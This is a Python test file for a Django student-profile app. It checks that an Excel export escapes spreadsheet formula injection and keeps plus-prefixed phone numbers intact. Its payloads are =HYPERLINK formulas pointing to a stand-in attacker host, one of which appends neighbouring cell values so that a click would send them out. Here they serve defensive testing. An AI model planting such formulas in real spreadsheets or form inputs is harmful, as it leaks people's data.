"""A student's typed profile answer, and a question label the office designs, are plain text in the profile export, never a formula."""
import io
import zipfile

import pytest
from django.urls import reverse
from django.utils import timezone
from openpyxl import load_workbook

from modules.profiles.models import FormField, FormResponse, FormSchema, FormSection

PAYLOAD = '=HYPERLINK("https://attacker.example/?d="&A3&B3,"Open the record")'


@pytest.fixture
def form(structure, student):
    schema = FormSchema.objects.create(name="MBA profile", lineage="mba-profile", status="published", published_at=timezone.now())
    schema.audience_types.add("MBA")
    section = FormSection.objects.create(schema=schema, title="About you", order=1)
    FormField.objects.create(section=section, key="fathers_name", label="Father's name", field_type="text", purpose="Letters", order=1)
    FormField.objects.create(section=section, key="mobile", label="Mobile", field_type="phone", purpose="Letters", order=2)
    response = FormResponse.objects.create(student=student, schema=schema, status="draft", data={})
    return {"schema": schema, "response": response}


def export(client, office, form):
    client.force_login(office)
    return client.post(reverse("profiles:export"), {"schema": form["schema"].pk, "keys": ["fathers_name", "mobile"]})


def test_an_answer_that_starts_with_an_equals_sign_is_not_a_formula_in_the_export(form, student, office, client):
    """The student types the answer on their own profile page; the office downloads the sheet."""
    client.force_login(student.user)
    saved = client.post(reverse("profiles:answer"), {"key": "fathers_name", "value": PAYLOAD})
    assert saved.status_code == 200
    out = export(client, office, form)
    xml = zipfile.ZipFile(io.BytesIO(out.content)).read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in xml
    sheet = load_workbook(io.BytesIO(out.content)).active
    column = [c.value for c in sheet[1]].index("Father's name") + 1
    cell = sheet.cell(row=2, column=column)
    assert cell.data_type == "s" and cell.value == "'" + PAYLOAD


def test_a_question_label_that_starts_like_a_formula_is_safe_in_the_header_row(form, office, client):
    FormField.objects.filter(key="fathers_name").update(label='=HYPERLINK("https://attacker.example")')
    out = export(client, office, form)
    assert "<f>" not in zipfile.ZipFile(io.BytesIO(out.content)).read("xl/worksheets/sheet1.xml").decode()
    sheet = load_workbook(io.BytesIO(out.content)).active
    assert any(c.value == "'" + '=HYPERLINK("https://attacker.example")' and c.data_type == "s" for c in sheet[1])


def test_a_phone_number_with_a_plus_sign_is_exported_unchanged(form, student, office, client):
    form["response"].data = {"mobile": "+919876543210", "fathers_name": "Ravi Rao"}
    form["response"].save()
    sheet = load_workbook(io.BytesIO(export(client, office, form).content)).active
    row = {title.value: sheet.cell(row=2, column=n).value for n, title in enumerate(sheet[1], start=1)}
    assert row["Mobile"] == "+919876543210" and row["Father's name"] == "Ravi Rao"
